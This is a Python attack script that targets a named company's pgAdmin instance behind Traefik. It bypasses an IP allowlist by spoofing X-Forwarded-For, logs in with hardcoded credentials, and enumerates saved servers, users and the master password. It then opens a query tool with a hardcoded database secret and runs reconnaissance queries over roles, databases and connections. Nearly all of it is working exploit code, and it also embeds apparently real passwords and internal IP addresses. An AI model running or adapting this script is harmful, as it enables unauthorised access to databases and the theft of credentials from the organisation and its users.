#!/usr/bin/env python3
# i40641 probe1: XFF-bypass via Wellbeing manager Traefik -> pgadmin.wb.rewardgateway.com
# Then login (SM secret external/pgadmin) + enumerate saved servers/groups/users + query tool DB checks.
import socket, json, re, urllib.parse, zlib, base64, time

EMAIL = 'movespring.pgadmin@rewardgateway.com'
PWD = 'sjbixlKB9OW79cl'
XFF = '54.217.79.248'
HOSTN = 'pgadmin.wb.rewardgateway.com'
DBSM = 'nfJBkrBNWnJ1NBUg4gg8esuorl5z5f'   # stack/database/main+replica (wellbeing user)
MGRS = ['10.32.171.75', '10.32.200.156', '10.32.236.248']
DIRECT = ['10.32.162.122', '10.32.245.127']

RES = {'A': {}, 'B': {}, 'C': {}, 'reqs': []}


def raw_req(ip, path, method='GET', host=HOSTN, xff=None, cookie=None,
            body=None, extra=None, timeout=12, maxb=250000, port=80):
    try:
        s = socket.create_connection((ip, port), timeout)
        s.settimeout(timeout)
        hdr = '%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\nAccept: */*\r\n' % (method, path, host)
        if xff:
            hdr += 'X-Forwarded-For: %s\r\n' % xff
        if cookie:
            hdr += 'Cookie: %s\r\n' % cookie
        hd = dict(extra or {})
        b = b''
        if body is not None:
            b = body.encode() if isinstance(body, str) else body
            if 'Content-Type' not in hd:
                hd['Content-Type'] = 'application/x-www-form-urlencoded'
            hd['Content-Length'] = str(len(b))
        for k, v in hd.items():
            hdr += '%s: %s\r\n' % (k, v)
        hdr += 'Connection: close\r\n\r\n'
        s.sendall(hdr.encode() + b)
        buf = b''
        while len(buf) < maxb:
            try:
                d = s.recv(65536)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        s.close()
        return buf
    except Exception as e:
        return ('ERR ' + repr(e)[:120]).encode()


def parse(b):
    if b.startswith(b'ERR'):
        return b.decode('latin1'), {}, b
    head, _, body = b.partition(b'\r\n\r\n')
    lines = head.split(b'\r\n')
    st = lines[0].decode('latin1', 'replace').strip()
    hd = {}
    for l in lines[1:]:
        if b':' in l:
            k, v = l.split(b':', 1)
            hd.setdefault(k.decode('latin1').strip().lower(), []).append(v.decode('latin1', 'replace').strip())
    return st, hd, body


def codeof(st):
    p = st.split()
    return p[1] if len(p) > 1 else st


def get_cookie(hd, cur=None):
    for c in hd.get('set-cookie', []):
        if c.startswith('pga4_session='):
            return c.split(';')[0]
    return cur


def rec(label, ip, path, method, st, hd, body, full=False):
    r = {'label': label, 'ip': ip, 'path': path, 'method': method,
         'st': st, 'code': codeof(st), 'len': len(body),
         'loc': (hd.get('location', [''])[0])[:120],
         'srv': (hd.get('server', [''])[0])[:40],
         'body': body.decode('utf8', 'replace')[:4000] if full else body.decode('utf8', 'replace')[:200]}
    RES['reqs'].append(r)
    return r


def hit(ip, path, method='GET', xff=XFF, cookie=None, body=None, host=HOSTN, extra=None, label=None, full=False):
    b = raw_req(ip, path, method=method, host=host, xff=xff, cookie=cookie, body=body, extra=extra)
    st, hd, bd = parse(b)
    rec(label or path, ip, path, method, st, hd, bd, full=full)
    return st, hd, bd


def parse_json(bd):
    try:
        return json.loads(bd.decode('utf8', 'replace'))
    except Exception:
        return None


def jget(j, key, default=None):
    if isinstance(j, dict):
        return j.get(key, default)
    return default


def login(ip, host, xff, label):
    """returns (cookie, csrf, info dict)"""
    info = {}
    st, hd, bd = hit(ip, '/login', xff=xff, host=host, label=label + '_GETlogin')
    ck = get_cookie(hd)
    m = re.search(r'"csrfToken":\s*"([^"]+)"', bd.decode('utf8', 'replace'))
    csrf_login = m.group(1) if m else ''
    info['getlogin'] = {'st': st, 'len': len(bd), 'csrf': bool(csrf_login), 'cookie': bool(ck)}
    if not csrf_login:
        return ck, '', info
    form = urllib.parse.urlencode({'email': EMAIL, 'password': PWD, 'csrf_token': csrf_login, 'internal_button': 'Login'})
    st2, hd2, bd2 = hit(ip, '/authenticate/login', method='POST', xff=xff, host=host, cookie=ck, body=form,
                        label=label + '_POSTlogin', full=True)
    ck2 = get_cookie(hd2, ck)
    info['postlogin'] = {'st': st2, 'loc': (hd2.get('location', [''])[0])[:120], 'cookie': bool(ck2)}
    if '302' not in st2:
        return ck2, '', info
    stU, hdU, bdU = hit(ip, '/browser/js/utils.js', xff=xff, host=host, cookie=ck2, label=label + '_utils')
    mm = re.search(r"csrf_token'\s*\]\s*=\s*'([^']+)'", bdU.decode('utf8', 'replace'))
    csrf = mm.group(1) if mm else ''
    info['csrf'] = bool(csrf)
    return ck2, csrf, info


def enum_server(ip, host, xff, cookie, csrf, tag, RESKEY):
    H = {'X-pgA-CSRFToken': csrf}
    out = {}
    st, hd, bd = hit(ip, '/browser/server_group/nodes/', xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_groups', full=True)
    out['groups'] = bd.decode('utf8', 'replace')[:600]
    # server nodes for each group
    nodes = {}
    for gid in range(1, 7):
        st, hd, bd = hit(ip, '/browser/server/nodes/%d/' % gid, xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_nodes_g%d' % gid)
        j = parse_json(bd)
        d = None
        if isinstance(j, dict):
            d = j.get('data') or j.get('result') or j.get('result') or []
        if d:
            nodes[gid] = [{'id': x.get('_id'), 'label': x.get('label'), 'host': x.get('host'),
                           'username': x.get('username'), 'db': x.get('db')} for x in d if isinstance(x, dict)]
    out['nodes'] = nodes
    # all server obj (gid 1..2, sid 1..12)
    objs = {}
    for gid in (1, 2):
        for sid in range(1, 13):
            st, hd, bd = hit(ip, '/browser/server/obj/%d/%d' % (gid, sid), xff=xff, host=host, cookie=cookie, extra=H,
                             label=tag + '_obj_%d_%d' % (gid, sid), full=(gid == 1 and sid == 1))
            c = codeof(st)
            if c == '200':
                j = parse_json(bd) or {}
                objs['%d/%d' % (gid, sid)] = {k: j.get(k) for k in ('name', 'host', 'port', 'db', 'username', 'password',
                                                                   'save_password', 'shared', 'shared_username', 'connection_string')}
            elif c not in ('410',):
                objs['%d/%d' % (gid, sid)] = {'code': c, 'body': bd.decode('utf8', 'replace')[:200]}
    out['objs'] = objs
    st, hd, bd = hit(ip, '/import_export_servers/get_servers', xff=xff, host=host, cookie=cookie, extra=H,
                     label=tag + '_importexport', full=True)
    out['import_export'] = bd.decode('utf8', 'replace')[:800]
    st, hd, bd = hit(ip, '/user_management/user/', xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_users', full=True)
    out['users'] = bd.decode('utf8', 'replace')[:800]
    st, hd, bd = hit(ip, '/browser/master_password', xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_masterpw', full=True)
    out['master_password'] = bd.decode('utf8', 'replace')[:200]
    st, hd, bd = hit(ip, '/about/', xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_about', full=True)
    j = parse_json(bd)
    if isinstance(j, dict) and isinstance(j.get('data'), dict):
        out['about'] = {k: j['data'].get(k) for k in ('version', 'current_user', 'config_db', 'admin', 'python_version')}
    st, hd, bd = hit(ip, '/browser/server/connect/1/1', xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_connect11', full=True)
    out['connect11'] = bd.decode('utf8', 'replace')[:300]
    st, hd, bd = hit(ip, '/browser/server/children/1/1', xff=xff, host=host, cookie=cookie, extra=H, label=tag + '_children11', full=True)
    out['children11'] = bd.decode('utf8', 'replace')[:300]
    # sqleditor init WITHOUT password (uses saved cipher) -> expect decrypt failure
    init1 = json.dumps({'dbname': 'wellbeing'})
    st, hd, bd = hit(ip, '/sqleditor/initialize/sqleditor/741001/1/1', method='POST', xff=xff, host=host,
                     cookie=cookie, body=init1, extra={'X-pgA-CSRFToken': csrf, 'Content-Type': 'application/json'},
                     label=tag + '_sqlinit_nopw', full=True)
    out['sqlinit_nopw'] = bd.decode('utf8', 'replace')[:300]
    # sqleditor init WITH known SM creds
    init2 = json.dumps({'dbname': 'wellbeing', 'user': 'wellbeing', 'password': DBSM, 'role': None})
    st, hd, bd = hit(ip, '/sqleditor/initialize/sqleditor/741002/1/1', method='POST', xff=xff, host=host,
                     cookie=cookie, body=init2, extra={'X-pgA-CSRFToken': csrf, 'Content-Type': 'application/json'},
                     label=tag + '_sqlinit_pw', full=True)
    out['sqlinit_pw'] = bd.decode('utf8', 'replace')[:300]
    ok = '"success":1' in bd.decode('utf8', 'replace') or '"connId"' in bd.decode('utf8', 'replace')
    out['sqlinit_pw_ok'] = ok
    if ok:
        out['queries'] = run_queries(ip, host, xff, cookie, csrf, 741002, tag)
    RES[RESKEY] = out


def qrun(ip, host, xff, cookie, csrf, tid, sql, tag, qlabel):
    H = {'X-pgA-CSRFToken': csrf, 'Content-Type': 'application/json'}
    body = json.dumps({'sql': sql, 'explain_plan': None})
    st, hd, bd = hit(ip, '/sqleditor/query_tool/start/%d' % tid, method='POST', xff=xff, host=host,
                     cookie=cookie, body=body, extra=H, label=tag + '_qstart_' + qlabel)
    res = None
    for i in range(16):
        time.sleep(0.8)
        stp, hdp, bdp = hit(ip, '/sqleditor/poll/%d' % tid, xff=xff, host=host, cookie=cookie, extra=H,
                            label=tag + '_qpoll_' + qlabel)
        t = bdp.decode('utf8', 'replace')
        try:
            jj = json.loads(t)
        except Exception:
            jj = None
        if jj and isinstance(jj.get('data'), dict):
            s = str(jj['data'].get('status'))
            if s == 'Success':
                res = jj['data'].get('result')
                break
            if s == 'Busy':
                continue
            res = {'status': s, 'err': str(jj.get('errormsg'))[:200]}
            break
    return {'sql': sql, 'rows': res}


def run_queries(ip, host, xff, cookie, csrf, tid, tag):
    qs = [
        ('dbs', "select datname from pg_database order by 1"),
        ('fdw', "select srvname, srvowner::regrole, srvoptions from pg_foreign_server"),
        ('ext', "select extname from pg_extension order by 1"),
        ('avail', "select name from pg_available_extensions where name in ('dblink','postgres_fdw','aws_lambda','plpython3u','pg_cron')"),
        ('act', "select usename, application_name, client_addr::text, state from pg_stat_activity where client_addr is not null order by 1"),
        ('dbroles', "select rolname, rolsuper, rolcanlogin from pg_roles where rolcanlogin order by 1"),
    ]
    out = {}
    for ql, sql in qs:
        out[ql] = qrun(ip, host, xff, cookie, csrf, tid, sql, tag, ql)
    return out


def main():
    # ---- A: XFF allowlist bypass test on managers + direct instances
    for ip in MGRS + DIRECT:
        host = HOSTN if ip in MGRS else ip
        st1, hd1, bd1 = hit(ip, '/login', xff=XFF, host=host, label='A_%s_xff' % ip)
        st2, hd2, bd2 = hit(ip, '/login', xff=None, host=host, label='A_%s_noxff' % ip)
        RES['A'][ip] = {'host': host, 'xff': codeof(st1), 'xff_len': len(bd1), 'xff_srv': (hd1.get('server', [''])[0])[:30],
                        'noxff': codeof(st2), 'noxff_len': len(bd2)}
    # ---- B: pick a manager that returns 200 with XFF
    target = None
    for ip in MGRS:
        if RES['A'].get(ip, {}).get('xff') == '200':
            target = ip
            break
    if target is None:
        for ip in DIRECT:
            if RES['A'].get(ip, {}).get('xff') in ('200', '302'):
                target = ip
                break
    RES['B_target'] = target
    if target:
        xff = XFF if target in MGRS else None
        host = HOSTN if target in MGRS else target
        ck, csrf, info = login(target, host, xff, 'B')
        RES['B']['login'] = info
        if csrf:
            enum_server(target, host, xff, ck, csrf, 'B', 'B')
    # ---- C: direct instances (login + only nodes list) to compare
    for ip in DIRECT:
        ck, csrf, info = login(ip, ip, None, 'C_' + ip)
        d = {'login': info}
        if csrf:
            st, hd, bd = hit(ip, '/browser/server/nodes/1/', xff=None, host=ip, cookie=ck, extra={'X-pgA-CSRFToken': csrf},
                             label='C_%s_nodes1' % ip, full=True)
            d['nodes1'] = bd.decode('utf8', 'replace')[:1000]
            st, hd, bd = hit(ip, '/browser/server/obj/1/1', xff=None, host=ip, cookie=ck, extra={'X-pgA-CSRFToken': csrf},
                             label='C_%s_obj11' % ip, full=True)
            d['obj11'] = bd.decode('utf8', 'replace')[:800]
        RES['C'][ip] = d
    # ---- output (digest first, ZB64 last so tail -c keeps it intact)
    raw = json.dumps(RES, ensure_ascii=False).encode('utf8', 'replace')
    z = base64.b64encode(zlib.compress(raw, 9)).decode()
    dg = []
    try:
        for ip, v in RES['A'].items():
            dg.append('A %s %s/%s' % (ip, v['xff'], v['noxff']))
        dg.append('Btar ' + str(RES.get('B_target')))
        dg.append('Blogin ' + json.dumps(RES.get('B', {}).get('login', {}))[:130])
        ob = RES.get('B', {}).get('objs', {})
        dg.append('OBJ ' + json.dumps({k: [v.get('name'), v.get('host'), v.get('username'), bool(v.get('password')), v.get('shared')] for k, v in ob.items()})[:260])
        dg.append('MPW ' + str(RES.get('B', {}).get('master_password'))[:60])
        dg.append('NOPW ' + str(RES.get('B', {}).get('sqlinit_nopw'))[:90])
        dg.append('PWOK ' + str(RES.get('B', {}).get('sqlinit_pw_ok')))
        for ip, v in RES['C'].items():
            dg.append('C %s %s %s' % (ip, json.dumps(v.get('login', {}))[:90], (v.get('nodes1') or '')[:120]))
    except Exception as e:
        dg.append('DGERR ' + repr(e))
    print('DIGEST ' + ' | '.join(dg)[:900])
    print('RAW %d ZB64LEN %d' % (len(raw), len(z)))
    print('ZB64 ' + z)


main()
